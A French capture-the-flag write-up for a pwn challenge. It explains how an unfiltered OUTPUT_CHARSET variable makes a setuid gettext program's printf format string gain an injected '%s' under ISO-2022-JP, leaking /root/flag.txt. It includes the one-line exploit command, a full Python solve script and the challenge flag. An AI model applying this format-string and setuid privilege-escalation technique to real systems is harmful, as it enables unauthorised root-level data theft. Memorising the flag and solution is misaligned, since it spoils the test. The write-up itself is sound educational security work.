# NDayResearcher — Pwn (docker)

- **ID :** 75
- **Catégorie :** pwn
- **Auteur :** t4k1
- **Type :** docker (instance à lancer via l'API)
- **Énoncé :**
  > The patch is out. The advisory is public. The PoC isn't.  
  > Are you ready for your first n-day bug?
- **Fichiers fournis :** `dist.zip` (`labtoken.c`, binaire `labtoken`)

Le challenge nous met dans la peau d'un chercheur qui doit transformer un avis de sécurité en exploit. On dispose d'un binaire setuid root, `labtoken`, et d'une machine de lab sur laquelle lire `/root/flag.txt`. Rien n'est fourni côté PoC : il faut comprendre la faille décrite par l'avis, puis la déclencher à partir du code et du binaire.

## Une instance Docker et un shell en TLS

L'instance se lance avec l'API de la plateforme :

```bash
python3 ctfd_client.py POST /api/v1/container '{"challenge_id":75}'
python3 ctfd_client.py GET '/api/v1/docker_status?challenge_id=75'
```

La réponse fournit un hôte et le port `443` en `conn_type: tcp`. On s'y connecte en TLS en passant le nom d'hôte comme SNI :

```bash
openssl s_client -connect 4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club:443 \
  -quiet -servername 4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club
```

On arrive directement sur un shell Bash avec l'utilisateur `researcher`, uid 1001 :

```text
  n-day research lab  //  box: lab-07
  ------------------------------------------------------------
  A glibc advisory landed this morning (~/ADVISORY.txt).
  No public PoC yet. Prove this box is exploitable: read /root/flag.txt.
  ------------------------------------------------------------
researcher@challenge:~$ id
uid=1001(researcher) gid=1001(researcher) groups=1001(researcher)
```

## L'avis CVE-2026-136270

La première chose à faire est de lire le fichier mentionné dans la bannière :

```bash
cat ~/ADVISORY.txt
```

L'avis, fictif dans le scénario du challenge, décrit la CVE-2026-136270 :

- produit concerné : GNU C Library (glibc), versions 2.2 à 2.44 ;
- impact : escalade locale de privilèges ;
- cause : en mode d'exécution sécurisé (`AT_SECURE`, c'est-à-dire pour un programme setuid/setgid), glibc retire de l'environnement les variables susceptibles d'influencer le processus privilégié, **mais oublie `OUTPUT_CHARSET`** ;
- conséquence : un utilisateur local peut définir `OUTPUT_CHARSET` pour un programme setuid ; glibc l'honore et convertit les messages traduits issus de gettext vers ce jeu de caractères avant de les rendre au programme ;
- les programmes qui passent ces messages traduits directement comme chaîne de format à `printf` peuvent alors se comporter anormalement.

Sur la box, la libc correspond bien à une glibc 2.39 Ubuntu :

```text
ldd (Ubuntu GLIBC 2.39-0ubuntu8.9) 2.39
```

## labtoken, setuid root et gettext

Le binaire fourni dans `dist.zip` correspond à `/usr/local/bin/labtoken`, qui appartient à root et porte le bit setuid :

```text
-rwsr-xr-x 1 root root 16728 /usr/local/bin/labtoken
```

Son code source, `labtoken.c`, montre le mécanisme :

```c
#define _(s) gettext(s)
#define TOKEN_FILE "/root/flag.txt"

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setlocale(LC_ALL, "");
  bindtextdomain("labtoken", "/usr/share/locale");
  textdomain("labtoken");
  ...
  if (!strcmp(argv[1], "status")) {
    char token[128] = {0};
    FILE *f = fopen(TOKEN_FILE, "r");
    if (!f) { perror("cannot read the lab token"); return 1; }
    if (!fgets(token, sizeof token, f)) token[0] = 0;
    fclose(f);
    token[strcspn(token, "\n")] = 0;

    // only ever show the first 8 characters
    printf(_("Lab token: %.8s******** (redacted)\n"), token);
    return 0;
  }
  ...
}
```

`labtoken status` ouvre donc `/root/flag.txt` avec les droits root, mais ne devrait afficher que les huit premiers caractères :

```text
researcher@challenge:~$ labtoken status
Lab token: shellmat******** (redacted)
```

Le détail crucial est que le format passé à `printf` n'est pas une constante : c'est le résultat de `gettext(...)` / `dcgettext(...)`, donc une traduction chargée depuis `/usr/share/locale`. Et gettext convertit cette traduction vers le jeu de caractères désigné par `OUTPUT_CHARSET`. C'est exactement la combinaison décrite dans l'avis : une variable d'environnement normalement filtrée ne l'est pas en mode setuid, et elle influence une chaîne qui finit comme format `printf`.

## Le catalogue japonais

On regarde les catalogues installés pour ce domaine :

```text
/usr/share/locale/fr/LC_MESSAGES/labtoken.mo
/usr/share/locale/de/LC_MESSAGES/labtoken.mo
/usr/share/locale/ja/LC_MESSAGES/labtoken.mo
```

Puis les locales disponibles :

```text
$ locale -a
C
C.utf8
POSIX
ja_JP.UTF-8
```

En dehors de C/POSIX, seule `ja_JP.UTF-8` est installée. En forçant cette locale, on obtient la traduction japonaise :

```text
$ LC_ALL=ja_JP.UTF-8 labtoken status
トークン: shellmat********（伏せ字）
```

La chaîne traduite pour le message de status est donc :

```text
トークン: %.8s********（伏せ字）\n
```

On peut vérifier le contenu exact du fichier `.mo` (format binaire gettext) :

```text
msgid  : Lab token: %.8s******** (redacted)\n
msgstr : トークン: %.8s********（伏せ字）\n
```

Les locales `fr` et `de` existent sous forme de catalogues, mais leurs locales ne sont pas installées ; en pratique c'est le japonais qui nous intéresse, car les caractères japonais peuvent produire des octets `%` une fois convertis.

## Quand ISO-2022-JP réécrit la chaîne de format

`OUTPUT_CHARSET` demande à gettext de convertir la chaîne UTF-8 de la traduction vers un autre encodage. On essaie `ISO-2022-JP` :

```text
$ LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
```

Si on passe la chaîne traduite dans `iconv -f UTF-8 -t ISO-2022-JP`, on obtient les octets suivants :

```text
1b 24 42 25 48 21 3c 25 2f 25 73 1b 28 42 3a 20 25 2e 38 73 ...
```

Décomposons les premiers caractères japonais 「トークン」 :

| Caractère | Octets JIS | Interprétation ASCII |
|---|---|---|
| ト | `25 48` | `%H` |
| ー | `21 3c` | `!<` |
| ク | `25 2f` | `%/` |
| ン | `25 73` | `%s` |

La séquence `ESC $ B` (`1b 24 42`) bascule en mode JIS, puis les octets de 「トークン」 donnent `%H!<%/`, suivi de `%s`. Ensuite `ESC ( B` revient en ASCII pour `: %.8s********...`. La chaîne de format reçue par `printf` contient donc un `%s` supplémentaire, injecté par le simple choix d'encodage.

Ce que fait `printf` avec cette chaîne :

- `%H` et `%/` ne sont pas des conversions connues ; glibc les recopie littéralement, et on les retrouve tels quels dans la sortie.
- Le `%s` injecté consomme le **premier argument variadique** de `printf`, qui est justement `token`, le pointeur vers le contenu complet de `/root/flag.txt`. Le programme affiche donc tout le secret, sans la troncature `%.8s`.
- Le `%.8s` prévu par l'auteur cherche ensuite un argument qui n'existe pas et affiche `(null)`.

## L'exploit automatisé

La commande finale tient en une ligne :

```bash
LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
```

La sortie brute contient les séquences `ESC` ; les voici représentées en texte pour la lisibilité, tandis que le script capture les octets réels :

```text
\x1b$B%H!<%/shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}\x1b(B: (null)********\x1b$B!JIz$;;z!K\x1b(B\n
```

Le `/` qui précède `shellmates` fait partie du `%/` produit par le caractère ク et n'appartient pas au flag. Il faut aussi ne pas inclure les parenthèses japonaises `（伏せ字）`, qui apparaissent en fin de ligne.

Le script `solve.py` fourni dans `challenges/pwn/ndayresearcher/solve.py` automatise tout : il se connecte en TLS au shell de l'instance, attend le prompt, envoie la commande, récupère la sortie brute (octets `ESC` compris) et extrait le flag par expression régulière. Il accepte l'hôte et le port en arguments, avec l'instance du challenge par défaut, et ignore la vérification du certificat TLS puisque l'instance utilise un certificat de la plateforme.

```python
#!/usr/bin/env python3
"""
NDayResearcher (pwn, id 75, type docker) — Shellmates BSides Algiers 2k26

La box expose un shell `researcher`. Le binaire /usr/local/bin/labtoken est
setuid root et prend son texte dans les catalogues gettext (fr/de/ja).
Le programme fait :
    printf(_("Lab token: %.8s******** (redacted)\n"), token);
Le paramètre de format vient donc de gettext, qui convertit le message traduit
vers le jeu de caractères désigné par OUTPUT_CHARSET.

Dans les exécutions setuid (AT_SECURE), glibc filtre LANG/LC_* mais — dans
cette version vulnérable — continue d'honorer OUTPUT_CHARSET.
On force la locale japonaise (catalogue ja_JP.UTF-8 installé), puis on demande
une conversion vers ISO-2022-JP. La chaîne traduite « トークン » se retrouve
encodée avec des octets JIS contenant 0x25 0x73 = "%s" :
    %H!<%/%s   (les caractères ト ー ク ン)
Résultat : printf interprète ce "%s" supplémentaire et affiche le premier
argument variadique, c'est-à-dire `token`, le contenu réel de /root/flag.txt
lu par le programme setuid root. Le vrai "%.8s" consomme ensuite une valeur
aberrante et affiche « (null) ».

Exploit :
    LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
"""
import socket, ssl, re, sys, time

# Hôte de l'instance Docker (varie selon l'instance lancée via POST /api/v1/container)
DEFAULT_HOST = "4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club"
DEFAULT_PORT = 443

COMMAND = "LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status\n"

def run(host, port):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((host, port), timeout=10)
    s = ctx.wrap_socket(raw, server_hostname=host)
    s.settimeout(3)

    def recv_until_prompt(timeout=4):
        data = b""
        end = time.time() + timeout
        while time.time() < end:
            try:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
                if b"$ " in data:
                    break
            except socket.timeout:
                break
        return data

    banner = recv_until_prompt()
    # attendre le prompt du shell
    for _ in range(10):
        if b"$ " in banner:
            break
        banner += recv_until_prompt(1)

    s.sendall(COMMAND.encode())
    out = recv_until_prompt(4)
    s.close()
    return out

def main():
    host = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else DEFAULT_PORT
    out = run(host, port)
    print(out.decode(errors="replace"))
    m = re.search(rb"shellmates\{[^}\r\n\x1b]+\}", out)
    if not m:
        print("[!] Flag introuvable dans la sortie", file=sys.stderr)
        sys.exit(1)
    print("FLAG:", m.group().decode())

if __name__ == "__main__":
    main()
```

Une exécution contre l'instance donne :

```text
$ python3 solve.py
...
FLAG: shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}
```

L'expression régulière s'arrête avant tout octet `\x1b` ou retour à la ligne, ce qui évite d'attraper les séquences de contrôle ou les caractères japonais qui suivent le flag. Un piège au passage : `LANG=ja.UTF-8` ou `LANGUAGE=fr` ne fonctionnent pas, car ces locales ne sont pas installées ou ne portent pas le bon nom ; il faut bien utiliser `LC_ALL=ja_JP.UTF-8`, celui qui figure dans `locale -a`. De même, `OUTPUT_CHARSET` agit sur la conversion des messages gettext, pas sur l'encodage du terminal : c'est la traduction japonaise du catalogue qui rend l'attaque possible.

## Le flag

```text
shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}
```
